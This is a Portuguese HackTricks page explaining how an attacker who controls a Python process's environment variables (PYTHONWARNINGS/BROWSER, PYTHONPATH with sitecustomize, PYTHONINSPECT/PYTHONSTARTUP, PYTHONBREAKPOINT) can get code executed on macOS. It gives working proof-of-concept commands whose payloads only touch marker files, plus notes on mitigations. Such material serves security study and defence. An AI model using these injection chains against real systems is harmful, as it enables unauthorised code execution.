# <span class="translation-source-anchor" id="macos-python-application-injection"></span>Injeção de aplicativos Python no macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>Por meio das variáveis de ambiente `PYTHONWARNINGS` e `BROWSER`

Se um invasor puder controlar o ambiente de um processo Python, a combinação de `PYTHONWARNINGS` e `BROWSER` poderá disparar a execução de comandos quando o Python importar o módulo `antigravity` ao processar uma opção de aviso criada especialmente. A técnica depende de o `antigravity` abrir uma URL com o módulo `webbrowser` do Python, que respeita a variável de ambiente `BROWSER`.<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>Por meio de `PYTHONPATH` e `sitecustomize.py`

Durante a inicialização normal, o módulo `site` do Python adiciona caminhos específicos do site e, em seguida, tenta importar um módulo chamado `sitecustomize`. Ao colocar um diretório legível pelo invasor no início de `PYTHONPATH`, um invasor que controla o ambiente do processo pode fazer com que o Python importe uma carga maliciosa antes do script de destino. A opção `-S` desativa a inicialização automática de `site`, enquanto o modo isolado (`-I`) ignora `PYTHONPATH` e implica `-s` e `-E`.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

Para obter persistência por meio de um site de usuário gravável, em vez de um `PYTHONPATH` herdado, consulte os [arquivos de inicialização Python `.pth`, `.start` e `usercustomize`](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize).

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>Por meio de `PYTHONINSPECT` e `PYTHONSTARTUP` após um script

No CPython 3.13+, um script iniciado com `PYTHONINSPECT=1` abre uma sessão interativa ao terminar. Se a entrada padrão for um terminal e o PyREPL estiver disponível, essa sessão executará o arquivo indicado por `PYTHONSTARTUP` **depois** do script de destino e antes do prompt. Assim, um invasor que controle ambas as variáveis herdadas e um arquivo de inicialização legível pode executar código no processo de destino sem modificar seu script. Este é um gatilho pós-script, não um mecanismo normal de inicialização.<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

Essa cadeia não executa o arquivo de inicialização em versões mais antigas do CPython, quando a entrada padrão não é um terminal ou quando `PYTHON_BASIC_REPL` força o REPL básico. `-E` e `-I` ignoram as variáveis `PYTHON*`. Verifique o interpretador e o contexto do terminal reais antes de confiar neste caminho.<sup>[[3]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="via-pythonbreakpoint"></span>Por meio de `PYTHONBREAKPOINT`

Desde o Python 3.7 (PEP 553), a função interna `breakpoint()` importa e chama o que quer que `sys.breakpointhook` indique, e esse destino é obtido da variável de ambiente **`PYTHONBREAKPOINT`** (`package.module.callable`). A importação do módulo indicado e a chamada da função executável ocorrem antes de o depurador aparecer normalmente; portanto, um invasor que controle o ambiente de um processo que chega a `breakpoint()` (comum em scripts de manutenção/depuração, e às vezes mantido em caminhos de produção) consegue executar código.<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

Ao contrário de `PYTHONWARNINGS`/`PYTHONPATH`, isso exige que o destino realmente chegue a uma chamada de `breakpoint()`, mas também funciona apenas por meio dos **efeitos colaterais da importação** do módulo indicado (aponte para qualquer módulo importável — por exemplo, um colocado no início de `PYTHONPATH` — cujo código de nível superior seja executado). Definir `PYTHONBREAKPOINT=0` desativa completamente o mecanismo.



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Hackeando com variáveis de ambiente - elttam](https://www.elttam.com/blog/env/)
- [2] [site — Gancho de configuração específico do site](https://docs.python.org/3/library/site.html)
- [3] [Linha de comando e ambiente do Python](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — breakpoint() integrado e PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [Despacho do REPL do interpretador CPython (`Modules/main.c`)](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [Execução do arquivo de inicialização do PyREPL do CPython (`Lib/_pyrepl/main.py`)](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
